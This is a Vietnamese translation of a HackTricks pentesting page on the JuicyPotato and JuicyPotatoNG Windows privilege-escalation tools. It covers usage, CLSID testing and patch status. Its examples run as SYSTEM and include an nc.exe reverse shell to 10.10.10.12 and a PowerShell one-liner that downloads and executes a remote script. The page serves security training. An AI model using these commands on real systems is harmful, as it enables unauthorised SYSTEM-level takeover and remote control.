# JuicyPotato

{{#include ../../banners/hacktricks-training.md}}

> [!WARNING] > JuicyPotato đã lỗi thời. Công cụ này thường hoạt động trên các phiên bản Windows đến Windows 10 1803 / Windows Server 2016. Các thay đổi của Microsoft bắt đầu được triển khai trong Windows 10 1809 / Server 2019 đã làm hỏng kỹ thuật ban đầu. Với các bản dựng đó trở lên, hãy cân nhắc các giải pháp thay thế hiện đại như PrintSpoofer, RoguePotato, SharpEfsPotato/EfsPotato, GodPotato và các công cụ khác. Xem trang bên dưới để biết các tùy chọn và cách sử dụng mới nhất.

{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}

## Juicy Potato (lạm dụng các đặc quyền quý giá) <a href="#juicy-potato-abusing-the-golden-privileges" id="juicy-potato-abusing-the-golden-privileges"></a>

_Một phiên bản được cải tiến của_ [_RottenPotatoNG_](https://github.com/breenmachine/RottenPotatoNG)_, có thêm chút “nước ép”, tức là **một công cụ leo thang đặc quyền cục bộ khác, từ tài khoản dịch vụ Windows lên NT AUTHORITY\SYSTEM**_<sup>[[1]](#references)</sup>

#### <span class="translation-source-anchor" id="you-can-download-juicypotato-from-httpsciappveyorcomprojectohpejuicy-potatobuildartifacts"></span>Bạn có thể tải juicypotato từ [https://ci.appveyor.com/project/ohpe/juicy-potato/build/artifacts](https://ci.appveyor.com/project/ohpe/juicy-potato/build/artifacts)

### <span class="translation-source-anchor" id="compatibility-quick-notes"></span>Ghi chú nhanh về khả năng tương thích

- Hoạt động ổn định đến Windows 10 1803 và Windows Server 2016 khi ngữ cảnh hiện tại có SeImpersonatePrivilege hoặc SeAssignPrimaryTokenPrivilege.
- Bị các biện pháp tăng cường bảo mật của Microsoft vô hiệu hóa trong Windows 10 1809 / Windows Server 2019 trở lên. Với các bản dựng đó, hãy ưu tiên những giải pháp thay thế được liên kết ở trên.

### Tóm tắt <a href="#summary" id="summary"></a>

[**Từ Readme của juicy-potato**](https://github.com/ohpe/juicy-potato/blob/master/README.md):<sup>[[1]](#references)</sup>

[RottenPotatoNG](https://github.com/breenmachine/RottenPotatoNG) và các [biến thể](https://github.com/decoder-it/lonelypotato) của nó tận dụng chuỗi leo thang đặc quyền dựa trên [`BITS`](<https://msdn.microsoft.com/en-us/library/windows/desktop/bb968799(v=vs.85).aspx>) [dịch vụ](https://github.com/breenmachine/RottenPotatoNG/blob/4eefb0dd89decb9763f2bf52c7a067440a9ec1f0/RottenPotatoEXE/MSFRottenPotato/MSFRottenPotato.cpp#L126) có trình nghe MiTM tại `127.0.0.1:6666` và khi bạn có các đặc quyền `SeImpersonate` hoặc `SeAssignPrimaryToken`. Trong quá trình rà soát một bản dựng Windows, chúng tôi phát hiện một cấu hình trong đó `BITS` bị cố ý tắt và cổng `6666` đã được sử dụng.

Chúng tôi quyết định vũ khí hóa [RottenPotatoNG](https://github.com/breenmachine/RottenPotatoNG): **Hãy chào đón Juicy Potato**.

> Để tìm hiểu lý thuyết, hãy xem [Rotten Potato - Leo thang đặc quyền từ tài khoản dịch vụ lên SYSTEM](https://foxglovesecurity.com/2016/09/26/rotten-potato-privilege-escalation-from-service-accounts-to-system/) và lần theo chuỗi liên kết cùng tài liệu tham khảo.<sup>[[4]](#references)</sup>

Ngoài `BITS`, có thể lạm dụng một số máy chủ COM. Chúng chỉ cần:

1. có thể được người dùng hiện tại khởi tạo; thông thường đó là “người dùng dịch vụ” có đặc quyền mạo danh
2. triển khai giao diện `IMarshal`
3. chạy với tư cách người dùng có đặc quyền cao (SYSTEM, Administrator, …)

Sau một số thử nghiệm, chúng tôi đã thu thập và kiểm tra một danh sách đầy đủ các [CLSID đáng chú ý](http://ohpe.it/juicy-potato/CLSID/) trên nhiều phiên bản Windows.

### Chi tiết hấp dẫn <a href="#juicy-details" id="juicy-details"></a>

JuicyPotato cho phép bạn:<sup>[[1]](#references)</sup>

- **CLSID mục tiêu** _chọn bất kỳ CLSID nào bạn muốn._ [_Tại đây_](http://ohpe.it/juicy-potato/CLSID/) _bạn có thể tìm thấy danh sách được sắp xếp theo hệ điều hành._
- **Cổng lắng nghe COM** _xác định cổng lắng nghe COM bạn muốn dùng (thay vì cổng 6666 được mã hóa cứng trong dữ liệu marshal)_
- **Địa chỉ IP lắng nghe COM** _liên kết máy chủ với bất kỳ địa chỉ IP nào_
- **Chế độ tạo tiến trình** _tùy vào đặc quyền của người dùng bị mạo danh, bạn có thể chọn một trong các chế độ sau:_
  - `CreateProcessWithToken` (cần `SeImpersonate`)
  - `CreateProcessAsUser` (cần `SeAssignPrimaryToken`)
  - `both`
- **Tiến trình cần khởi chạy** _khởi chạy tệp thực thi hoặc tập lệnh nếu khai thác thành công_
- **Tham số tiến trình** _tùy chỉnh các tham số của tiến trình được khởi chạy_
- **Địa chỉ máy chủ RPC** _để thực hiện theo cách kín đáo, bạn có thể xác thực với máy chủ RPC bên ngoài_
- **Cổng máy chủ RPC** _hữu ích nếu bạn muốn xác thực với máy chủ bên ngoài và tường lửa đang chặn cổng `135`…_
- **Chế độ KIỂM TRA** _chủ yếu dùng để kiểm thử, chẳng hạn như kiểm tra CLSID. Chế độ này tạo DCOM và in ra người dùng của mã thông báo. Xem_ [_tại đây để kiểm thử_](http://ohpe.it/juicy-potato/Test/)

### Cách sử dụng <a href="#usage" id="usage"></a>

```
T:\>JuicyPotato.exe
JuicyPotato v0.1

Mandatory args:
-t createprocess call: <t> CreateProcessWithTokenW, <u> CreateProcessAsUser, <*> try both
-p <program>: program to launch
-l <port>: COM server listen port


Optional args:
-m <ip>: COM server listen address (default 127.0.0.1)
-a <argument>: command line argument to pass to program (default NULL)
-k <ip>: RPC server ip address (default 127.0.0.1)
-n <port>: RPC server listen port (default 135)
```

### Lời kết <a href="#final-thoughts" id="final-thoughts"></a>

[**Từ Readme của juicy-potato**](https://github.com/ohpe/juicy-potato/blob/master/README.md#final-thoughts):<sup>[[1]](#references)</sup>

Nếu người dùng có đặc quyền `SeImpersonate` hoặc `SeAssignPrimaryToken` thì bạn có thể trở thành **SYSTEM**.

Gần như không thể ngăn chặn việc lạm dụng tất cả các Máy chủ COM này. Bạn có thể nghĩ đến việc sửa đổi quyền của các đối tượng này thông qua `DCOMCNFG`, nhưng chúc may mắn—việc này sẽ rất khó khăn.

Giải pháp thực sự là bảo vệ các tài khoản và ứng dụng nhạy cảm chạy bằng tài khoản `* SERVICE`. Việc dừng `DCOM` chắc chắn sẽ ngăn chặn hành vi khai thác này, nhưng có thể ảnh hưởng nghiêm trọng đến hệ điều hành bên dưới.

Từ: [http://ohpe.it/juicy-potato/](http://ohpe.it/juicy-potato/)<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="juicypotatong-2022"></span>JuicyPotatoNG (2022 trở đi)

JuicyPotatoNG tái hiện khả năng leo thang đặc quyền cục bộ kiểu JuicyPotato trên các phiên bản Windows hiện đại bằng cách kết hợp:<sup>[[2]](#references)</sup>
- Phân giải DCOM OXID tới máy chủ RPC cục bộ trên một cổng được chọn, tránh trình lắng nghe cũ dùng địa chỉ 127.0.0.1:6666 được mã hóa cứng.
- Một hook SSPI để thu thập và mạo danh thông tin xác thực SYSTEM đến mà không cần RpcImpersonateClient; nhờ đó cũng có thể dùng CreateProcessAsUser khi chỉ có SeAssignPrimaryTokenPrivilege.
- Mẹo đáp ứng các ràng buộc kích hoạt DCOM (ví dụ: yêu cầu trước đây về nhóm INTERACTIVE khi nhắm đến các lớp PrintNotify / ActiveX Installer Service).

Lưu ý quan trọng (hành vi thay đổi theo các bản dựng):<sup>[[2]](#references)</sup>
- Tháng 9 năm 2022: Kỹ thuật ban đầu hoạt động trên các mục tiêu Windows 10/11 và Server được hỗ trợ, bằng cách sử dụng “mẹo INTERACTIVE”.
- Bản cập nhật tháng 1 năm 2023 từ các tác giả: Sau đó, Microsoft đã chặn mẹo INTERACTIVE. Một CLSID khác ({A9819296-E5B3-4E67-8226-5E72CE9E1FB7}) khôi phục khả năng khai thác, nhưng theo bài đăng của họ, chỉ áp dụng trên Windows 11 / Server 2022.

Cách sử dụng cơ bản (xem trợ giúp để biết thêm cờ):

```
JuicyPotatoNG.exe -t * -p "C:\Windows\System32\cmd.exe" -a "/c whoami"  
# Useful helpers:  
#  -b  Bruteforce all CLSIDs (testing only; spawns many processes)  
#  -s  Scan for a COM port not filtered by Windows Defender Firewall  
#  -i  Interactive console (only with CreateProcessAsUser)
```

Nếu bạn nhắm đến Windows 10 1809 / Server 2019, nơi JuicyPotato cổ điển đã được vá, hãy ưu tiên các giải pháp thay thế được liên kết ở đầu (RoguePotato, PrintSpoofer, EfsPotato/GodPotato, v.v.). NG có thể phù hợp tùy tình huống, dựa vào bản dựng và trạng thái dịch vụ.

## <span class="translation-source-anchor" id="examples"></span>Ví dụ

Lưu ý: Truy cập [trang này](https://ohpe.it/juicy-potato/CLSID/) để xem danh sách CLSID có thể thử.

### <span class="translation-source-anchor" id="get-a-ncexe-reverse-shell"></span>Lấy một shell ngược nc.exe

```
c:\Users\Public>JuicyPotato -l 1337 -c "{4991d34b-80a1-4291-83b6-3328366b9097}" -p c:\windows\system32\cmd.exe -a "/c c:\users\public\desktop\nc.exe -e cmd.exe 10.10.10.12 443" -t *

Testing {4991d34b-80a1-4291-83b6-3328366b9097} 1337
......
[+] authresult 0
{4991d34b-80a1-4291-83b6-3328366b9097};NT AUTHORITY\SYSTEM

[+] CreateProcessWithTokenW OK

c:\Users\Public>
```

### <span class="translation-source-anchor" id="powershell-rev"></span>Shell ngược Powershell

```
.\jp.exe -l 1337 -c "{4991d34b-80a1-4291-83b6-3328366b9097}" -p c:\windows\system32\cmd.exe -a "/c powershell -ep bypass iex (New-Object Net.WebClient).DownloadString('http://10.10.14.3:8080/ipst.ps1')" -t *
```

### <span class="translation-source-anchor" id="launch-a-new-cmd-if-you-have-rdp-access"></span>Khởi chạy CMD mới (nếu bạn có quyền truy cập RDP)

![Shell ngược Powershell - Khởi chạy CMD mới (nếu bạn có quyền truy cập RDP): Khởi chạy CMD mới (nếu bạn có quyền truy cập RDP)](<../../images/image (300).png>)

## <span class="translation-source-anchor" id="clsid-problems"></span>Sự cố CLSID

Thông thường, CLSID mặc định mà JuicyPotato sử dụng **không hoạt động** và khai thác thất bại. Thường cần thử nhiều lần mới tìm được **CLSID hoạt động**. Để xem danh sách CLSID có thể thử cho một hệ điều hành cụ thể, bạn nên truy cập trang này:

- [https://ohpe.it/juicy-potato/CLSID/](https://ohpe.it/juicy-potato/CLSID/)

### <span class="translation-source-anchor" id="checking-clsids"></span>**Kiểm tra CLSID**

Trước tiên, bạn sẽ cần một số tệp thực thi ngoài juicypotato.exe.

Tải xuống [Join-Object.ps1](https://github.com/ohpe/juicy-potato/blob/master/CLSID/utils/Join-Object.ps1) rồi nạp vào phiên PS của bạn; đồng thời tải xuống và chạy [GetCLSID.ps1](https://github.com/ohpe/juicy-potato/blob/master/CLSID/GetCLSID.ps1). Tập lệnh đó sẽ tạo danh sách các CLSID có thể dùng để kiểm tra.

Tiếp theo, tải xuống [test_clsid.bat ](https://github.com/ohpe/juicy-potato/blob/master/Test/test_clsid.bat)(thay đổi đường dẫn đến danh sách CLSID và tệp thực thi juicypotato), rồi chạy tệp đó. Nó sẽ lần lượt thử từng CLSID; **khi số cổng thay đổi, điều đó có nghĩa là CLSID đã hoạt động**.

**Kiểm tra** các CLSID hoạt động **bằng tham số -c**

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Tệp README của Juicy Potato (ohpe/juicy-potato)](https://github.com/ohpe/juicy-potato/blob/master/README.md)
- [2] [Cho JuicyPotato cơ hội thứ hai: JuicyPotatoNG (decoder.it)](https://decoder.cloud/2022/09/21/giving-juicypotato-a-second-chance-juicypotatong/)
- [3] [Trang dự án Juicy Potato (ohpe.it)](http://ohpe.it/juicy-potato/)
- [4] [Rotten Potato - Leo thang đặc quyền từ tài khoản dịch vụ lên SYSTEM](https://foxglovesecurity.com/2016/09/26/rotten-potato-privilege-escalation-from-service-accounts-to-system/)

{{#include ../../banners/hacktricks-training.md}}
